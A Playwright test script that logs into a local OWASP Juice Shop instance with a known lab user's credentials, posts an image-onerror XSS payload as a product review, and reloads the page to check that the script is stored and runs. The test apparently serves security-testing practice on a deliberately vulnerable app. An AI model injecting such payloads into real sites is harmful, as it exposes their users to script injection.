const { test, expect } = require('@playwright/test');

const {closeWelcomePopup} = require('../../utils/popup-handler');

test('Stored XSS - Product Review', async ({ page }) => {
  // XSS Detection Handler

  page.on('dialog', async dialog => {

    console.log('STORED XSS EXECUTED');
    console.log('Alert Message:', dialog.message());

    await dialog.dismiss();
  });

  // Open Juice Shop
  await page.goto('http://localhost:3000');

  await page.waitForTimeout(3000);

  // Close startup popup
  await closeWelcomePopup(page);

  await page.goto(
    'http://localhost:3000/#/login'
  );

  // Enter email
  await page.locator('#email')
    .fill('jim@juice-sh.op');

  // Enter password
  await page.locator('#password')
    .fill('ncc-1701');

  // Click login
  await page.locator('#loginButton')
    .click();

  console.log('Logged in');

  await page.waitForTimeout(4000);

  // Open Product

  await page.locator('text=Apple Juice')
    .click();

  console.log('Product opened');

  await page.waitForTimeout(4000);

  // Scroll to Review Section
  const reviewTextarea =
    page.locator('textarea');

  await reviewTextarea.scrollIntoViewIfNeeded();

  await page.waitForTimeout(2000);

  // XSS Payload
  const payload =
    `<img src=x onerror=alert('stored-review')>`;

  console.log('Payload:', payload);

  // Fill Review

  await reviewTextarea.fill(payload);

  console.log('Review text entered');

  await page.waitForTimeout(2000);

  // Click Submit Review Button
  const submitButton =page.locator('button:has-text("Submit")');

  // Verify button visible
  await expect(submitButton).toBeVisible();

  // Click submit
  await submitButton.click();

  console.log('Review submitted');

  await page.waitForTimeout(5000);

  // RELOAD PAGE
  console.log('Reloading page to verify persistence...');

  await page.reload();

  await page.waitForTimeout(5000);

  // Verify Stored Payload Appears
  const pageContent = await page.content();

  if (pageContent.includes(payload)) {
    console.log('Payload persisted in page content');
  } else {
    console.log('Payload NOT found after reload');
  }

  // Extra wait to detect alert execution
  await page.waitForTimeout(5000);

  console.log('\n Stored XSS test completed\n');
});